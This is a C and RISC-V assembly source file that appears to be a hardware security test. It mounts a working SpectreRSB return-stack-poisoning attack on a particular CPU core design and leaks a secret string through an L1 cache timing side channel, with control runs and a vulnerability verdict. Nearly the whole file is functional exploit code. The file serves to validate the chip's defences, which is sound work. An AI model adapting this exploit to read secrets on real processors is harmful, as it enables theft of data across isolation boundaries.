/**
 * spectre-v5: Return Stack Buffer poisoning (SpectreRSB / ret2spec).
 *
 * The core predicts returns from a return-address stack (rapt_ras_spec.sv,
 * Depth=16) with three views over one architectural ring (`commit_data`):
 * a committed ring that speculation NEVER overwrites, a decode NOS queue and a
 * fetch delta buffer.  On flush the decode/fetch views are restored to the
 * committed top (rapt_ras_spec.sv flush branch), so wrong-path pushes are
 * discarded -- a wrong-path call cannot corrupt the architectural stack.  A
 * return therefore only mispredicts to a gadget if the COMMITTED ring already
 * holds that gadget address when the victim `ret` pops it.
 *
 * Push/pop encodings (rapt_pkg::ras_action): JAL/JALR push when rd is x1/x5;
 * JALR pops when rs1 is x1/x5 and rd != rs1.  The poison exploits this to push
 * WITHOUT popping: `jal t0, leaf` (rd=x5) pushes the return address -- the
 * instruction right after the jal, which IS the gadget -- and links into t0,
 * leaving ra (the real return address) intact.  The leaf returns with
 * `jalr x0, t0, 0` (rs1=x6, not a link register) so the RAS does NOT pop.  Each
 * iteration leaves one gadget address on the committed ring; after Depth pushes
 * the ring is full of gadget addresses and the real return address has been
 * overflowed out.  A final `ret` (rs1=x1, rd=x0 -> pop) then pops a gadget
 * address: fetch redirects to the gadget (rapt_bpu.sv npc mux, RETU + BTB tag
 * match), the gadget transiently reads the secret and touches probe[secret],
 * and the ret resolves to ra (the real caller) -> flush.  The BTB RETU tag
 * requirement means the trigger site must have executed once before it
 * redirects, so the controls run many rounds.
 *
 * Transient window: EarlyBranchRecovery (rapt_backend.sv) flushes as soon as the
 * ret resolves, so the ret's target register ra is made to depend on a
 * non-early-out divider chain (xor ra,ra,0 after two divu) -- the architectural
 * target is unchanged but the ret cannot resolve until the chain completes,
 * holding the wrong-path gadget open long enough to allocate L1 (the same
 * stateless-divider technique spectre-v1/v2 use).
 *
 * Transient isolation: the poison architecturally executes the gadget while
 * filling, so probe[secret] is stripped from L1D AFTER the fill and BEFORE the
 * trigger with branch-free congruent loads (the RAS is untouched), and scoring
 * is L1-only.  A hit then requires a transient RSB redirect, not the
 * architectural poisoning touch.  The null arm poisons toward probe[0].  A probe
 * control (architectural gadget touch) and an injection control (a poisoned ret
 * that must transiently allocate L1) make the verdict rigorous: if injection
 * does not fire the verdict is INCONCLUSIVE, never a false NOT_VULNERABLE.
 */
#include "bench.h"

#ifndef SECURITY_ATTACK_ROUNDS
#define SECURITY_ATTACK_ROUNDS 80
#endif
#ifndef SECURITY_SECRET_LEN
#define SECURITY_SECRET_LEN 8
#endif
#define RSB_DEPTH 16

static uint8_t probe_array[SC_PROBE_ENTRIES * SC_PROBE_STRIDE]
    __attribute__((aligned(SC_PAGE_BYTES)));
static const char secret_str[] = "The Magic Words are Squeamish Ossifrage.";
static volatile uint8_t null_byte;

/* Branch-free congruent eviction load (mirrors sc_evict_l1_line): touch one
 * line then advance by the runtime stride.  No branch, so the poisoned RAS
 * survives the eviction between fill and trigger. */
#define RSB_EV_LOAD "  lbu t5, 0(t2)\n  add t2, t2, a5\n"

/* rsb_poison_ret(probe_base, secret_addr, probe_stride, depth, evbase, evstride)
 *   a0=probe base, a1=&secret byte, a2=probe stride, a3=fill depth,
 *   a4=congruent eviction base, a5=eviction stride.  ra holds the real return
 *   address throughout (the fill links into t0).  Fills the committed ring with
 *   `depth` gadget addresses (push, no pop), strips probe[secret] from L1 with
 *   branch-free congruent loads, widens the window by delaying ra, then pops a
 *   poisoned entry so the gadget runs transiently. */
__asm__(
    ".section .text.sc_rsb,\"ax\",@progbits\n"
    ".balign 4\n"
    ".globl rsb_poison_ret\n"
    "rsb_poison_ret:\n"
    "  mv t4, a3\n"
    "1:\n"
    "  jal t0, 3f\n"          /* push return addr = gadget (2f); link t0, keep ra */
    "2:\n"                    /* gadget: transient secret read + probe touch */
    "  lbu t5, 0(a1)\n"
    "  mul t5, t5, a2\n"
    "  add t5, t5, a0\n"
    "  lbu t6, 0(t5)\n"
    "  addi t4, t4, -1\n"
    "  bnez t4, 1b\n"
    "  mv t2, a4\n"           /* branch-free L1 eviction of probe[secret] */
    RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD
    RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD
    RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD
    RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD RSB_EV_LOAD
    "  fence\n"
    "  li a1, 3\n"            /* widen window: ra depends on a divider chain */
    "  li a2, -1\n"
    "  divu t2, a2, a1\n"
    "  divu t2, t2, a1\n"
    "  xor t2, t2, t2\n"
    "  xor ra, ra, t2\n"      /* ra = real_target ^ 0, but resolves late */
    "  ret\n"                 /* poisoned pop -> gadget; ra=real -> flush */
    "3:\n"
    "  jalr x0, t0, 0\n");    /* leaf returns to gadget via t0: no RAS pop */
extern void rsb_poison_ret(void *probe_base, const void *secret_addr,
                           uintptr_t probe_stride, int depth, void *evbase,
                           uintptr_t evstride);

__attribute__((noinline))
static void gadget_secret(void) {
  volatile uint8_t t =
      probe_array[(uintptr_t)(uint8_t)secret_str[0] * SC_PROBE_STRIDE];
  (void)t;
}

static uintptr_t rsb_evstride(const sc_geom_t *g) {
  uintptr_t s = g->l1_stride;
  if (s < SC_LINE_BYTES)
    s = SC_PAGE_BYTES;
  if (s > SC_EVICT_LINE_MAX_STRIDE)
    s = SC_EVICT_LINE_MAX_STRIDE;
  return s;
}

static void *rsb_evbase(const void *addr, uintptr_t s) {
  return sc_evict_line_arena + ((uintptr_t)addr & (s - 1));
}

/* One poisoned-return round toward the secret byte at secret_addr. */
static void rsb_round(const void *secret_addr, const sc_geom_t *g) {
  uintptr_t s = rsb_evstride(g);
  uintptr_t off = (uintptr_t)(uint8_t)*(const volatile uint8_t *)secret_addr
                  * SC_PROBE_STRIDE;
  void *ev = rsb_evbase(probe_array + off, s);
  rsb_poison_ret(probe_array, secret_addr, SC_PROBE_STRIDE, RSB_DEPTH, ev, s);
  sc_fence();
}

static int read_byte(int idx, const sc_geom_t *g, uint32_t tries,
                     uint32_t *score) {
  sc_score_t atk;
  sc_score_reset(&atk);
  for (uint32_t t = 0; t < tries; t++) {
    rsb_round(&secret_str[idx], g);
    sc_probe_array_l1(probe_array, g, &atk, 0x51de + t);
    atk.rounds++;
  }
  int best = sc_argmax(&atk);
  *score = atk.hits[best];
  return best;
}

int main(void) {
  if (sc_time_selfcheck("spectre-v5") != 0)
    return 1;
  sc_geom_t g;
  sc_calibrate(&g);
  if (sc_evict_selftest(&g) != 0) {
    printf("SCRESULT spectre-v5 ERROR reason=evict\n");
    return 1;
  }
  for (int i = 0; i < SC_PROBE_ENTRIES; i++)
    probe_array[(uintptr_t)i * SC_PROBE_STRIDE] = 0;
  sc_fence();
  null_byte = 0;
  uint32_t R = SECURITY_ATTACK_ROUNDS;
  int expect = (uint8_t)secret_str[0];
  uintptr_t s = rsb_evstride(&g);
  void *ev0 = rsb_evbase(probe_array + (uintptr_t)expect * SC_PROBE_STRIDE, s);

  /* Probe control: an architectural gadget touch must register at L1 latency. */
  sc_score_t pos;
  sc_score_reset(&pos);
  for (uint32_t r = 0; r < R; r++) {
    sc_evict_capacity(&g);
    sc_fence();
    gadget_secret();
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &pos, 0xb0b + r, expect);
    pos.rounds++;
  }
  int pos_ok = sc_pos_ok(&pos, expect, R);

  /* Injection control: a poisoned return must transiently allocate L1.  This
   * certifies the RSB-redirect + window machinery; if it fails the channel is
   * inconclusive (short window / BTB RETU not populated), not immune. */
  sc_score_t inj;
  sc_score_reset(&inj);
  for (uint32_t r = 0; r < R; r++) {
    rsb_poison_ret(probe_array, &secret_str[0], SC_PROBE_STRIDE, RSB_DEPTH,
                   ev0, s);
    sc_fence();
    sc_probe_array_pos_l1(probe_array, &g, &inj, 0x1000 + r, expect);
    inj.rounds++;
  }
  int inj_ok = sc_pos_ok(&inj, expect, R);
  int ctrl_ok = pos_ok && inj_ok;
  printf("[spectre-v5] controls probe=%d inject=%d\n", pos_ok, inj_ok);

  uint8_t recovered[SECURITY_SECRET_LEN];
  uint32_t scores[SECURITY_SECRET_LEN];
  int matched = 0;
  printf("[spectre-v5] leaking %d bytes via RSB poisoning:\n",
         SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++) {
    int got = read_byte(i, &g, R, &scores[i]);
    recovered[i] = (uint8_t)got;
    int ok = (got == (uint8_t)secret_str[i]);
    matched += ok;
    printf("  [%2d] want=0x%02x got=0x%02x score=%u/%u %s\n",
           i, (uint8_t)secret_str[i], got, (unsigned)scores[i],
           (unsigned)R, ok ? "OK" : "miss");
  }

  /* Rigorous single-byte verdict: attack toward secret[0], null toward 0. */
  sc_score_t atk, nul;
  sc_score_reset(&atk);
  sc_score_reset(&nul);
  for (uint32_t r = 0; r < R; r++) {
    rsb_round(&secret_str[0], &g);
    sc_probe_array_l1(probe_array, &g, &atk, 0x2222 + r);
    atk.rounds++;
    rsb_round((const void *)&null_byte, &g);
    sc_probe_array_l1(probe_array, &g, &nul, 0x3333 + r);
    nul.rounds++;
  }
  sc_decision_t d = sc_decide(&atk, &nul, expect, ctrl_ok);
  sc_result_inj("spectre-v5", &d, pos_ok, inj_ok, expect, R, &g);

  int multibit_ok = ctrl_ok && matched >= (SECURITY_SECRET_LEN + 1) / 2;
  printf("SCRESULT spectre-v5-multibit %s pos=%d inj=%d leaked=%d/%d rounds=%u\n",
         !ctrl_ok ? "INCONCLUSIVE" : (multibit_ok ? "VULNERABLE" : "NOT_VULNERABLE"),
         pos_ok, inj_ok, matched, SECURITY_SECRET_LEN, (unsigned)R);
  printf("[spectre-v5] recovered %d/%d bytes: ", matched, SECURITY_SECRET_LEN);
  for (int i = 0; i < SECURITY_SECRET_LEN; i++)
    putchar((recovered[i] > 31 && recovered[i] < 127) ? recovered[i] : '?');
  putchar('\n');
  if (d.verdict == SC_VULNERABLE || multibit_ok)
    printf("[spectre-v5] VULNERABLE: RSB poisoning leak\n");
  else if (!ctrl_ok)
    printf("[spectre-v5] INCONCLUSIVE: probe=%d inject=%d control failed\n",
           pos_ok, inj_ok);
  else
    printf("[spectre-v5] NOT VULNERABLE: RSB restored on flush (mitigated)\n");
  return 0;
}